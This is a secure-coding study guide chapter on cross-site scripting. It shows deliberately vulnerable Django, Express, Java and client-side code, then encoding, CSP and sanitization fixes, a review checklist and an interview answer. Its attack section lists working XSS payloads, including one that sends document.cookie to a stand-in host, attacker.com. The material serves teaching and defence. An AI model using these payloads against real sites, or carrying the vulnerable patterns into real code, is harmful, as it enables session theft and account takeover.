# 2. CROSS-SITE SCRIPTING (XSS)

**OWASP Category:** A03:2021 — Injection
**PortSwigger Lab:** Cross-site scripting
**CWE:** CWE-79

---

## 2A. Reflected XSS

### The Vulnerable Code

```python
# VULNERABLE — User input reflected in HTML without encoding
# views.py (Django with safe filter misuse)

from django.shortcuts import render

def search(request):
    query = request.GET.get('q', '')

    # Problem: Marking user input as safe disables auto-escaping
    return render(request, 'search.html', {'query': query})
```

```html
<!-- VULNERABLE — search.html template -->
<!-- |safe filter disables Django's auto-escaping -->
<h2>Search results for: {{ query|safe }}</h2>

<!-- Also vulnerable — using autoescape off block -->
{% autoescape off %}
<p>You searched for: {{ query }}</p>
{% endautoescape %}
```

```javascript
// VULNERABLE — Express / Node.js with innerHTML
// server.js

app.get('/search', (req, res) => {
    const query = req.query.q;

    // Server-side reflection without encoding
    res.send(`
        <html>
        <body>
            <h2>Results for: ${query}</h2>
        </body>
        </html>
    `);
});
```

```java
// VULNERABLE — Java Servlet direct write
// SearchServlet.java

protected void doGet(HttpServletRequest req,
                     HttpServletResponse resp) {
    String query = req.getParameter("q");

    resp.setContentType("text/html");
    PrintWriter out = resp.getWriter();
    out.println("<h2>Results for: " + query + "</h2>");
}
```

**What an attacker does:**

```
# Basic reflected XSS
https://shop.example.com/search?q=<script>alert(document.cookie)</script>

# Stealing session cookies
https://shop.example.com/search?q=<script>
  fetch('https://attacker.com/steal?c='+document.cookie)
</script>

# Event handler bypass (when <script> is filtered)
https://shop.example.com/search?q=<img src=x onerror=alert(1)>

# SVG payload
https://shop.example.com/search?q=<svg onload=alert(1)>

# Inside an attribute context
https://shop.example.com/search?q=" onfocus=alert(1) autofocus="
```

---

## 2B. Stored XSS

### The Vulnerable Code

```python
# VULNERABLE — Stored XSS in comment system
# views.py

def post_comment(request):
    comment_text = request.POST.get('comment', '')
    article_id = request.POST.get('article_id')

    # Stores raw HTML — no sanitization
    Comment.objects.create(
        article_id=article_id,
        author=request.user,
        body=comment_text  # Attacker stores: <script>steal()</script>
    )
    return redirect(f'/articles/{article_id}')

def view_article(request, article_id):
    article = Article.objects.get(id=article_id)
    comments = Comment.objects.filter(article_id=article_id)

    return render(request, 'article.html', {
        'article': article,
        'comments': comments
    })
```

```html
<!-- VULNERABLE — article.html rendering stored XSS -->
{% for comment in comments %}
<div class="comment">
    <!-- |safe renders the stored script tag -->
    <p>{{ comment.body|safe }}</p>
</div>
{% endfor %}
```

---

## 2C. DOM-Based XSS

### The Vulnerable Code

```html
<!-- VULNERABLE — Client-side DOM XSS -->
<script>
// Source: location.hash (user-controlled)
// Sink: innerHTML (executes HTML/JS)

const query = new URLSearchParams(window.location.search).get('q');

// VULNERABLE SINK — innerHTML parses and executes
document.getElementById('results').innerHTML =
    'You searched for: ' + query;

// Other vulnerable sinks:
// document.write(query)
// element.outerHTML = query
// eval(query)
// setTimeout(query, 1000)
// element.setAttribute('onclick', query)
// jQuery: $(query), .html(query), .append(query)
</script>
```

**Attack:**

```
https://shop.example.com/search#<img src=x onerror=alert(document.cookie)>

# The payload never reaches the server — executes entirely in the browser.
# Server logs show nothing. WAF sees nothing. IDS sees nothing.
```

---

## Fix — Tier 1: Context-Aware Output Encoding

```python
# FIXED — Django: Remove |safe, let auto-escaping work

# views.py — No change needed, Django auto-escapes by default
def search(request):
    query = request.GET.get('q', '')
    return render(request, 'search.html', {'query': query})
```

```html
<!-- FIXED — search.html — NO |safe filter -->
<!-- Django auto-escapes: < becomes &lt;  > becomes &gt; -->
<h2>Search results for: {{ query }}</h2>

<!-- Output in HTML attribute context — Django handles this too -->
<input type="text" value="{{ query }}">

<!-- STILL VULNERABLE even with auto-escape — JS context -->
<!-- Django's HTML escaping does NOT protect JavaScript contexts -->
<script>
    var query = "{{ query }}";  // VULNERABLE — XSS via "-alert(1)-"
</script>

<!-- FIXED — Use json_script filter for JS context -->
{{ query|json_script:"search-query" }}
<script>
    const query = JSON.parse(
        document.getElementById('search-query').textContent
    );
    // Safe — json_script escapes for JS context
</script>
```

```java
// FIXED — Java with OWASP Encoder library
import org.owasp.encoder.Encode;

// HTML body context
out.println("<h2>Results for: "
    + Encode.forHtml(query) + "</h2>");

// HTML attribute context
out.println("<input value=\""
    + Encode.forHtmlAttribute(query) + "\">");

// JavaScript context
out.println("<script>var q = '"
    + Encode.forJavaScript(query) + "';</script>");

// URL parameter context
out.println("<a href='/search?q="
    + Encode.forUriComponent(query) + "'>Link</a>");

// CSS context
out.println("<div style='color: "
    + Encode.forCssString(query) + "'>");
```

---

## Fix — Tier 2: Content Security Policy (CSP)

```python
# middleware.py — CSP header as defense in depth

class CSPMiddleware:
    def __init__(self, get_response):
        self.get_response = get_response

    def __call__(self, request):
        response = self.get_response(request)

        # Strict CSP — blocks inline scripts even if XSS exists
        response['Content-Security-Policy'] = (
            "default-src 'self'; "
            "script-src 'self' 'nonce-{nonce}'; "  # Only nonced scripts execute
            "style-src 'self' 'unsafe-inline'; "
            "img-src 'self' data: https:; "
            "font-src 'self'; "
            "connect-src 'self'; "
            "frame-ancestors 'none'; "  # Also prevents clickjacking
            "base-uri 'self'; "
            "form-action 'self'"
        ).format(nonce=request.csp_nonce)

        return response
```

```html
<!-- Template with CSP nonce — only this script executes -->
<script nonce="{{ request.csp_nonce }}">
    // Legitimate application script
    const data = {{ data|json_script:"data" }};
</script>

<!-- Injected script has no nonce — CSP blocks it -->
<script>alert('XSS')</script>
<!-- Browser console: Refused to execute inline script
     because it violates CSP directive: "script-src 'self' 'nonce-abc123'" -->
```

---

## Fix — Tier 3: HTML Sanitization (When Rich Text is Required)

```python
# sanitizers.py — When you MUST allow some HTML (e.g., comments with bold/italic)

import bleach

ALLOWED_TAGS = ['b', 'i', 'u', 'a', 'p', 'br', 'ul', 'ol', 'li']
ALLOWED_ATTRS = {
    'a': ['href', 'title'],  # Only allow href and title on links
}
ALLOWED_PROTOCOLS = ['https']  # No javascript: protocol

def sanitize_comment(raw_html):
    """
    Sanitize user-submitted HTML.
    Strips all tags/attributes not in allowlist.
    """
    clean = bleach.clean(
        raw_html,
        tags=ALLOWED_TAGS,
        attributes=ALLOWED_ATTRS,
        protocols=ALLOWED_PROTOCOLS,
        strip=True  # Remove disallowed tags entirely
    )
    return clean

# Usage in view:
def post_comment(request):
    raw_body = request.POST.get('comment', '')

    Comment.objects.create(
        article_id=request.POST.get('article_id'),
        author=request.user,
        body=sanitize_comment(raw_body)  # Sanitized before storage
    )
```

```javascript
// FIXED — DOM XSS prevention in client-side code

// WRONG — innerHTML is a dangerous sink
document.getElementById('results').innerHTML =
    'You searched for: ' + query;

// RIGHT — textContent never parses HTML
document.getElementById('results').textContent =
    'You searched for: ' + query;

// When you need DOM manipulation:
const div = document.createElement('div');
div.textContent = query;  // Safe text node
document.getElementById('results').appendChild(div);

// For jQuery:
// WRONG:  $('#results').html(query);
// RIGHT:  $('#results').text(query);
```

**Source Code Review Checklist for XSS:**

```
☐ Search for |safe, mark_safe(), SafeString in Django templates
☐ Search for {% autoescape off %} blocks
☐ Search for innerHTML, outerHTML, document.write in JS
☐ Search for .html(), .append() with user data in jQuery
☐ Search for eval(), setTimeout(string), new Function(string)
☐ Search for v-html in Vue.js, dangerouslySetInnerHTML in React
☐ Check for missing CSP headers
☐ Check for user input in <script> blocks, even with encoding
☐ Check href/src attributes for javascript: protocol injection
☐ Verify output encoding matches the context (HTML vs JS vs URL vs CSS)
```

---

### The Interview Answer — XSS

> *"XSS occurs when user-controlled input is rendered in a browser context without proper output encoding. The three variants — reflected, stored, and DOM-based — differ in delivery mechanism but share the same root cause: untrusted data reaching a dangerous sink. The primary fix is context-aware output encoding — HTML entities for body context, JavaScript escaping for script context, URL encoding for href attributes. Modern frameworks like Django and React auto-escape by default, so the code review focus shifts to bypass patterns: |safe filters, dangerouslySetInnerHTML, innerHTML assignments, and autoescape-off blocks. CSP with strict nonces is the strongest defense-in-depth layer because it blocks script execution even when an encoding gap exists. For stored XSS where rich text is a business requirement, server-side HTML sanitization with an allowlist library like Bleach or DOMPurify strips dangerous elements before storage."*
